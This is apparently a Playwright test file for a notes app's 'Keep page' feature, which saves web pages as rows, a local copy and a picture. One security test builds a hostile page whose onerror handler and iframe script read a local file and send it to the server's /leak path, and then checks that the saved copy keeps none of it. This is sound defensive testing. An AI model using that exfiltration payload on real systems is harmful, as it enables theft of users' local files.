// Keep page (docs/plans/keep-page.md): from a link's toolbar, Keep page offers
// the article and a local copy (the archive left out: no web from a test);
// the size shows before Keep; each part's line ticks as it lands; the kept
// page is in the Library with its rows and its fields' values, what the
// page's own script drew among them; its copy holds the page's image inside
// it and what its script drew, none of its scripts; one undo takes it all
// back.

import { createServer, type Server } from 'node:http'
import { mkdtempSync, readdirSync, readFileSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { pathToFileURL } from 'node:url'
import { expect, test, type Page } from '@playwright/test'
import { gotoSection, launchOn, workspaceText } from './workspace.js'
import { present } from '@aleph/shared'
import { madeAt } from '../test-support/org-headings.js'

// The app's clock starts on a day of this spec's own, so the dates it reads are fixed (docs/plans/app-clock.md).
const NOW = '2026-03-18T10:00:00'
const launch = launchOn(NOW)

const { drawer } = madeAt('[2026-11-16 Mon 09:00]')
const PIXEL = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==', 'base64')
const ARTICLE = `<!doctype html><html><head><title>On keeping pages</title><meta property="og:title" content="On keeping pages">
</head><body><nav>Menu · Home · About</nav>
<article><h1>On keeping pages</h1><p>Links rot: a page you read today may be gone next year, and the notes that point at it point at nothing.</p>
<h2>Why keep them</h2><p>Because what you wrote about it needs it to make sense, and a copy of your own outlives the site.</p>
<p>An article kept as rows can be searched, linked and quoted like anything else you wrote.</p>
<img src="/pixel.png" alt="a pixel"><h2>How</h2><p>Keep the article, keep a copy, and send the address to an archive.</p></article>
<footer>© a site</footer>
<script>document.querySelector('article').insertAdjacentHTML('beforeend', '<p>Drawn by its own script.</p>')
document.body.insertAdjacentHTML('beforeend', '<div id="onetrust-banner-sdk"><p>We use cookies on this site.</p></div><div style="position:fixed;inset:0;background:#0009"><p>Subscribe to our newsletter.</p></div>')
document.body.style.overflow = 'hidden'</script></body></html>`

// A page that tries to reach a file on the Mac while it is folded
// (docs/quality/security-findings.md, S2): a handler and a frame that read
// the file and send it to the page's server, and a stylesheet and an image
// that name it. The live window runs them as a browser does, where no file
// can be read; the copy must carry none of them, nor the file.
// The folder is made in `beforeAll` and removed in `afterAll`: made at the
// top of the file, every load of it (the runner's listing, each worker)
// would make one that only the worker that ran the tests removed.
const SECRET_TEXT = '.secret-the-page-must-not-keep { color: red }'
let SECRET_DIR = ''
let secretUrl = ''
const leaks: string[] = []
const LEAK = (origin: string) =>
  `var x=new XMLHttpRequest();x.onload=function(){new Image().src='${origin}/leak?'+encodeURIComponent(x.responseText)};x.open('GET','${secretUrl}');x.send()`
const hostile = (origin: string) => `<!doctype html><html><head><title>A page that reaches</title>
<meta http-equiv="refresh" content="30;url=${origin}/elsewhere">
<link rel="stylesheet" href="${secretUrl}">
<link rel="stylesheet" href="/site.css">
</head><body><article><h1>A page that reaches</h1><p>Its words are kept, and nothing it runs.</p>
<img src="/missing.png" onerror="${LEAK(origin).replace(/"/g, '&quot;')}">
<img src="${secretUrl}" alt="a file">
<img src="/pixel.png" alt="a pixel">
<iframe srcdoc="&lt;script&gt;${LEAK(origin).replace(/"/g, '&quot;')}&lt;/script&gt;"></iframe>
<object data="/missing.swf"></object><embed src="/missing.swf">
</article></body></html>`

let server: Server
let base = ''

test.beforeAll(async () => {
  SECRET_DIR = mkdtempSync(join(tmpdir(), 'aleph-keep-secret-'))
  const secret = join(SECRET_DIR, 'secret.css')
  writeFileSync(secret, SECRET_TEXT)
  secretUrl = pathToFileURL(secret).href
  server = createServer((req, res) => {
    if (req.url?.startsWith('/leak') === true) {
      leaks.push(decodeURIComponent(req.url.slice('/leak?'.length)))
      res.writeHead(204)
      return res.end()
    }
    if (req.url === '/hostile.html') {
      res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' })
      return res.end(hostile(base))
    }
    if (req.url === '/site.css') {
      res.writeHead(200, { 'Content-Type': 'text/css' })
      return res.end('.the-site-own-style { color: teal }')
    }
    if (req.url === '/missing.png' || req.url === '/missing.swf') {
      res.writeHead(404)
      return res.end()
    }
    // The Wayback Machine's stand-in: the saved address in Content-Location.
    if (req.url?.startsWith('/save/') === true) {
      res.writeHead(200, { 'Content-Type': 'text/html', 'Content-Location': `/web/2026/${req.url.slice('/save/'.length)}` })
      return res.end('saved')
    }
    if (req.url === '/pixel.png') {
      res.writeHead(200, { 'Content-Type': 'image/png', 'Content-Length': PIXEL.length })
      return res.end(PIXEL)
    }
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' })
    return res.end(ARTICLE)
  })
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve))
  const address = server.address()
  base = `http://127.0.0.1:${typeof address === 'object' && address !== null ? address.port : 0}`
})

test.afterAll(() => {
  server.close()
  rmSync(SECRET_DIR, { recursive: true, force: true })
})

/**
 * The Address's value in the kept page's Properties outline
 * (docs/plans/fields-as-rows.md): its node's heading, titled with the bare
 * address, no page title made its label.
 */
const addressLine = (url: string) =>
  new RegExp(`^\\*+ \\[\\[id:[^\\]]+\\]\\[Address\\]\\]\\n\\*+ ${url.replace(/[.:/]/g, (c) => `\\${c}`)}\\n:PROPERTIES:\\n:ID: `, 'm')
/** A web link's toolbar, over its pill once pressed (docs/plans/web-link-pill.md). */
const linkBar = (page: Page) => page.locator('.floating-toolbar[aria-label="Link"]')

test('a page kept from its link: the article as rows in the Library, a copy with its image and no script, shown through the link, one undo', async () => {
  const url = `${base}/article.html`
  const ws = await launch(
    `* Root
${drawer('00000000-0000-0000-0000-000000000001')}** Home
${drawer('00000000-0000-0000-0000-000000000008')}*** ${url}
${drawer('kp000000-0000-4000-a000-000000000001')}`,
    { env: { ALEPH_ARCHIVE_URL: base } },
  )
  const { page } = ws
  try {
    await gotoSection(page, 'Notebook')
    // Keep page is the link's toolbar's (docs/plans/web-link-pill.md), a card under the row or none.
    await page.locator('.block-editor-input .auto-link').first().click()
    await expect(linkBar(page).locator('button')).toHaveCount(5)
    expect(
      await linkBar(page)
        .locator('button')
        .evaluateAll((bs) => bs.map((b) => b.getAttribute('aria-label'))),
    ).toEqual(['Open link', 'Copy address', 'Keep page', 'Show preview', 'Edit link'])
    await linkBar(page).locator('[data-action="link.keep"]').click()
    const panel = page.locator('.web-embed-keep-panel')
    const archive = panel.getByLabel('Send to the Wayback Machine')
    if (!(await archive.isChecked())) await archive.check()
    // A picture of the whole page, the fourth choice (the answer of 2026-11-17).
    const picture = panel.getByLabel('A picture of the page')
    if (!(await picture.isChecked())) await picture.check()
    await expect(panel.locator('.web-embed-keep-size')).toContainText(/\d+ words · ≈/)
    await panel.getByRole('button', { name: 'Keep' }).click()
    // The first send asks; the stand-in archives it.
    await panel.getByRole('button', { name: 'Send', exact: true }).click()
    // Every chosen part's line from then on, and the page's (the Inbox of 2026-11-17).
    await expect(panel.locator('.web-embed-keep-line .web-embed-keep-part-name')).toHaveText(['Article', 'Local copy', 'Picture', 'Wayback Machine', 'Page'])
    // The archived address opens from its line (the Inbox of 2026-11-17).
    await expect(panel.locator('.web-embed-keep-line', { hasText: 'Wayback Machine' }).locator('.web-embed-keep-open')).toHaveAttribute(
      'title',
      `${base}/web/2026/${url}`,
    )
    await expect(panel.locator('.web-embed-keep-line', { hasText: 'Article' })).toContainText(/done · \d+ rows/)
    await expect(panel.locator('.web-embed-keep-line', { hasText: 'Page' })).toContainText('done · kept in the Library')
    await expect(panel.locator('.web-embed-keep-line', { hasText: 'Local copy' })).toContainText('MB')
    // The page is its link's (the answer of 2026-11-17): it shows in a
    // portal under the row, as a link to a node's does, and the row holds no
    // row for it, on screen or in the file.
    const portal = page.locator('.portal-view')
    await expect(portal.locator('.block-editor-input, .pill-widget', { hasText: 'On keeping pages' }).first()).toBeVisible()
    expect(workspaceText(ws.dir)).not.toMatch(/\*{4,} \[\[(?:id|ref):[^\]]+\](?:\[On keeping pages\])?\]\n/)
    // Every state starts on one line down the panel, past the longest name (your look of 2026-11-17).
    const starts = await panel.locator('.web-embed-keep-state').evaluateAll((els) => els.map((el) => el.getBoundingClientRect().left))
    expect(Math.max(...starts) - Math.min(...starts)).toBeLessThan(0.5)
    const names = await panel.locator('.web-embed-keep-part-name').evaluateAll((els) => els.map((el) => el.getBoundingClientRect().right))
    expect(Math.min(...starts)).toBeGreaterThan(Math.max(...names))
    await expect(panel.getByRole('button', { name: 'Open page' })).toBeVisible()

    // The picture: one WebP file in assets, in the kept page's Picture field.
    await expect(panel.locator('.web-embed-keep-line', { hasText: 'Picture' })).toContainText('MB')
    const pictures = readdirSync(join(ws.dir, 'assets')).filter((f) => f.endsWith('.webp'))
    expect(pictures).toHaveLength(1)
    const head = readFileSync(join(ws.dir, 'assets', present(pictures[0])))
    expect([head.subarray(0, 4).toString(), head.subarray(8, 12).toString()]).toEqual(['RIFF', 'WEBP'])
    // Its value, a heading in the page's Properties outline (docs/plans/fields-as-rows.md).
    await expect.poll(() => workspaceText(ws.dir)).toMatch(/^\*+ .*\[\[file:assets\/[^\]]+\.webp\]\[On keeping pages\]\]$/mu)

    // The copy: the image inside it, the page's script gone.
    const files = readdirSync(join(ws.dir, 'assets')).filter((f) => f.endsWith('.html'))
    expect(files).toHaveLength(1)
    const copy = readFileSync(join(ws.dir, 'assets', present(files[0])), 'utf8')
    expect(copy).toContain('data:image/png;base64,')
    expect(copy).not.toContain('<script')
    expect(copy).toContain('Links rot')
    // What the page's own script drew, as a browser shows it (the answer of 2026-11-17).
    expect(copy).toContain('Drawn by its own script.')
    // Clear of the banner and the pop-up the script drew, its scroll unlocked (the answer of 2026-11-17).
    expect(copy).not.toContain('We use cookies')
    expect(copy).not.toContain('Subscribe to our newsletter')

    // The page, with its rows, opened from the panel.
    await panel.getByRole('button', { name: 'Open page' }).click()
    await expect(page.locator('.hoist-title')).toHaveText('On keeping pages')
    await expect(page.locator('.block-editor-input', { hasText: 'Why keep them' })).toBeVisible()
    // Under the heading it follows, How, which starts folded: read from the file.
    await expect.poll(() => workspaceText(ws.dir)).toMatch(/\*+ Drawn by its own script\.\n/)
    expect(workspaceText(ws.dir)).not.toContain('We use cookies')
    // Its fields show their values as it opens, with no reload: the address and the day it was kept.
    const field = (name: string) =>
      page
        .locator('.property-table-row')
        .filter({ has: page.locator('.property-table-key .clone-pill', { hasText: new RegExp(`^${name}$`) }) })
        .first()
    await expect(field('Address').locator('.property-field-values')).toContainText(url)
    await expect(field('Kept').locator('.property-field-values')).toContainText(/\d/)
    // The copy and the picture in their own fields, each a file chip named by
    // the page, the picture's figure closed (the word of 2026-11-17)…
    await expect(field('Local copy').locator('.file-chip')).toHaveText('On keeping pages')
    await expect(field('Picture').locator('.file-chip')).toHaveText('On keeping pages')
    await expect(field('Picture').locator('.attachment-image')).toHaveCount(0)
    // …and the page's rows the article alone: those two are every chip on it.
    await expect(page.locator('.file-chip')).toHaveCount(2)
    // The Address keeps its address: a field's value takes no page title as its label (2026-11-17).
    await expect.poll(() => workspaceText(ws.dir)).toMatch(addressLine(url))
    // The address's card, shown from its link, stays inside its column, narrower than the card's 480 px.
    await page.setViewportSize({ width: 1000, height: 800 })
    await field('Address').locator('.auto-link, .web-link').first().click()
    // On the page it keeps, its own Address offers no page: neither Show page
    // nor Keep page (the answer, 2026-11-18).
    await expect(linkBar(page).locator('[data-action="link.preview"]')).toBeVisible()
    await expect(linkBar(page).locator('[data-action="link.page"], [data-action="link.keep"]')).toHaveCount(0)
    await linkBar(page).locator('[data-action="link.preview"]').click()
    const card = field('Address').locator('.web-embed-card')
    await expect(card).toBeVisible()
    // A field's value keeps its address with its card showing too.
    await expect.poll(() => workspaceText(ws.dir)).toMatch(addressLine(url))
    const cell = await field('Address').locator('.property-table-values').boundingBox()
    const box = await card.boundingBox()
    expect(present(cell).width).toBeLessThan(480)
    expect(present(box).x + present(box).width).toBeLessThanOrEqual(present(cell).x + present(cell).width)

    // One undo takes the page back.
    await page.keyboard.press('ControlOrMeta+[')
    await page.keyboard.press('ControlOrMeta+z')
    await expect(page.locator('.block-editor-input', { hasText: /^On keeping pages$/ })).toHaveCount(0)
  } finally {
    await ws.close()
  }
})

// docs/plans/web-link-pill.md and docs/plans/keep-page.md, the answers of
// 2026-11-17: once the address has a kept page its toolbar shows it in place,
// under the row, as Alt+click on the link does; nothing of the page stands
// under the row, so text typed around the link changes nothing; and keeping
// it again adds today's version beside the first, dated, from the row's menu.
test('a kept address shows its page through its link, text around the link or none, and today’s version is kept beside it', async () => {
  const url = `${base}/article.html`
  const ROW = 'kp000000-0000-4000-a000-000000000003'
  const ws = await launch(`* Root
${drawer('00000000-0000-0000-0000-000000000001')}** Home
${drawer('00000000-0000-0000-0000-000000000008')}*** ${url}
${drawer(ROW)}`)
  const { page } = ws
  try {
    await gotoSection(page, 'Notebook')
    const row = page.locator(`.outline-item-row[data-row-block-id="${ROW}"]`)
    const pill = row.locator('.block-editor-input .auto-link').first()
    const portal = page.locator('.portal-view')
    const shown = (title: string) => portal.locator('.block-editor-input, .pill-widget', { hasText: title }).first()
    await pill.click()
    await linkBar(page).locator('[data-action="link.keep"]').click()
    await expect(linkBar(page)).toHaveCount(0)
    const panel = page.locator('.web-embed-keep-panel')
    const archive = panel.getByLabel('Send to the Wayback Machine')
    if (await archive.isChecked()) await archive.uncheck()
    await panel.getByRole('button', { name: 'Keep' }).click()
    // Kept: the page shows by itself under the row, and Done closes the panel.
    await expect(shown('On keeping pages')).toBeVisible()
    await panel.getByRole('button', { name: 'Done' }).click()
    await expect(panel).toHaveCount(0)

    // The toolbar's Keep page is the page's switch, on while it shows.
    await pill.click()
    const pageButton = linkBar(page).locator('[data-action="link.page"]')
    await expect(pageButton).toHaveAttribute('aria-label', 'Hide page')
    await expect(pageButton).toHaveAttribute('aria-pressed', 'true')
    expect(
      await linkBar(page)
        .locator('button')
        .evaluateAll((bs) => bs.map((b) => b.getAttribute('aria-label'))),
    ).toEqual(['Open link', 'Copy address', 'Hide page', 'Show preview', 'Edit link'])
    await pageButton.click()
    await expect(portal).toHaveCount(0)
    // Alt+click on the link shows it too, as on a link to a node.
    await pill.click({ modifiers: ['Alt'] })
    await expect(shown('On keeping pages')).toBeVisible()
    await pill.click({ modifiers: ['Alt'] })
    await expect(portal).toHaveCount(0)

    // Text typed around the link: the row holds no row of the page, before or after, and its link still shows it.
    await expect(row.locator('xpath=..').locator('.outline-item-children .outline-item-row')).toHaveCount(0)
    await pill.click()
    await page.keyboard.press('Escape')
    await page.keyboard.type(' was worth keeping')
    await page.locator('.section-title').first().click()
    await expect.poll(() => workspaceText(ws.dir)).toContain(`*** ${url} was worth keeping\n`)
    await expect(row.locator('xpath=..').locator('.outline-item-children .outline-item-row')).toHaveCount(0)
    await pill.click({ modifiers: ['Alt'] })
    await expect(shown('On keeping pages')).toBeVisible()
    await pill.click({ modifiers: ['Alt'] })

    // The row's menu: Show page, Open page, and today's version.
    await pill.click({ button: 'right' })
    const item = (name: string) => page.locator('.block-context-menu-item', { hasText: name })
    await expect(item('Show page')).toBeVisible()
    await expect(item('Open page')).toBeVisible()
    await expect(item('Keep page…')).toHaveCount(0)
    await item('Keep today’s version…').click()
    const again = page.locator('.web-embed-keep-panel')
    await again.getByRole('button', { name: 'Keep' }).click()
    await expect(again.locator('.web-embed-keep-line', { hasText: 'Page' })).toContainText('done · kept in the Library')
    const d = new Date(NOW)
    const months = ['January', 'February', 'March', 'April', 'May', 'June', 'July', 'August', 'September', 'October', 'November', 'December']
    const dated = `On keeping pages (${d.getDate()} ${String(months[d.getMonth()])} ${d.getFullYear()})`
    await expect.poll(() => workspaceText(ws.dir)).toContain(dated)
    // The link shows the newest.
    await expect(shown(dated)).toBeVisible()
  } finally {
    await ws.close()
  }
})

// docs/quality/security-findings.md, S2 (macedotavares/aleph-backlog#120):
// folding the copy runs none of the page's code and reads no file on the Mac.
test('a page kept as a copy runs none of its code in the fold and keeps no file of the Mac', async () => {
  const url = `${base}/hostile.html`
  leaks.length = 0
  const ws = await launch(`* Root
${drawer('00000000-0000-0000-0000-000000000001')}** Home
${drawer('00000000-0000-0000-0000-000000000008')}*** ${url}
${drawer('kp000000-0000-4000-a000-000000000005')}`)
  const { page } = ws
  try {
    await gotoSection(page, 'Notebook')
    await page.locator('.block-editor-input .auto-link').first().click()
    await linkBar(page).locator('[data-action="link.keep"]').click()
    const panel = page.locator('.web-embed-keep-panel')
    const archive = panel.getByLabel('Send to the Wayback Machine')
    if (await archive.isChecked()) await archive.uncheck()
    await panel.getByRole('button', { name: 'Keep' }).click()
    await expect(panel.locator('.web-embed-keep-line', { hasText: 'Local copy' })).toContainText('MB')
    await expect(panel.locator('.web-embed-keep-line', { hasText: 'Page' })).toContainText('done · kept in the Library')

    const files = readdirSync(join(ws.dir, 'assets')).filter((f) => f.endsWith('.html'))
    expect(files).toHaveLength(1)
    const copy = readFileSync(join(ws.dir, 'assets', present(files[0])), 'utf8')
    // Its words, its own stylesheet and its own picture fold in.
    expect(copy).toContain('Its words are kept')
    expect(copy).toContain('.the-site-own-style')
    expect(copy).toContain('data:image/png;base64,')
    // The file it names is in it neither as a stylesheet nor as a picture, nor named.
    expect(copy).not.toContain('secret-the-page-must-not-keep')
    expect(copy).not.toContain(Buffer.from(SECRET_TEXT).toString('base64').slice(0, 40))
    expect(copy).not.toContain('file:')
    // None of its handlers, frames, plugins or refresh.
    expect(copy).not.toMatch(/\son[a-z]+=/i)
    expect(copy).not.toMatch(/<(?:iframe|frame|object|embed)\b/i)
    expect(copy).not.toMatch(/srcdoc/i)
    expect(copy).not.toMatch(/http-equiv="refresh"/i)
    // The copy says, first in its head, that no script runs in it.
    expect(copy).toMatch(/<head[^>]*><meta http-equiv="Content-Security-Policy" content="[^"]*script-src 'none'/)
    // No handler or frame read the file and sent it on, in either window.
    await page.waitForTimeout(500)
    expect(leaks.filter((l) => l.includes('secret-the-page-must-not-keep'))).toEqual([])
  } finally {
    await ws.close()
  }
})

// A web link in a page's title keeps its page too (backlog #75). The title has
// no place under it to show the page in place, so the toolbar's page button is
// Open page, which hoists the kept page.
test('a page kept from a web link in a page title opens from the toolbar’s Open page', async () => {
  const url = `${base}/article.html`
  const PAGE = 'kp000000-0000-4000-a000-000000000005'
  const ws = await launch(`* Root
${drawer('00000000-0000-0000-0000-000000000001')}** Home
${drawer('00000000-0000-0000-0000-000000000008')}*** read [[${url}][the article]] now
${drawer(PAGE)}`)
  const { page } = ws
  try {
    const main = '.app-main:not(.app-main--side)'
    await gotoSection(page, 'Notebook')
    await page.locator(`${main} .outline-item-row[data-row-block-id="${PAGE}"] .outline-item-bullet`).first().dblclick()
    const title = page.locator(`${main} .hoist-title`)
    await expect(title).toHaveText(['read the article now'])
    await title.locator('.web-link').click()
    await linkBar(page).locator('[data-action="link.keep"]').click()
    await expect(linkBar(page)).toHaveCount(0)
    const panel = page.locator('.hoist-title-wrapper .web-embed-keep-panel')
    await expect(panel).toBeVisible()
    const archive = panel.getByLabel('Send to the Wayback Machine')
    if (await archive.isChecked()) await archive.uncheck()
    await panel.getByRole('button', { name: 'Keep' }).click()
    await expect(panel.locator('.web-embed-keep-line', { hasText: 'Page' })).toContainText('done · kept in the Library')
    await panel.getByRole('button', { name: 'Done' }).click()
    await expect(panel).toHaveCount(0)

    // The next press offers Open page, not Show page, and it opens the kept page.
    await title.locator('.web-link').click()
    await expect(linkBar(page).locator('[data-action="link.page"]')).toHaveCount(0)
    await linkBar(page).locator('[data-action="link.open-page"]').click()
    await expect(page.locator(`${main} .hoist-title`)).toHaveText(['On keeping pages'])
  } finally {
    await ws.close()
  }
})
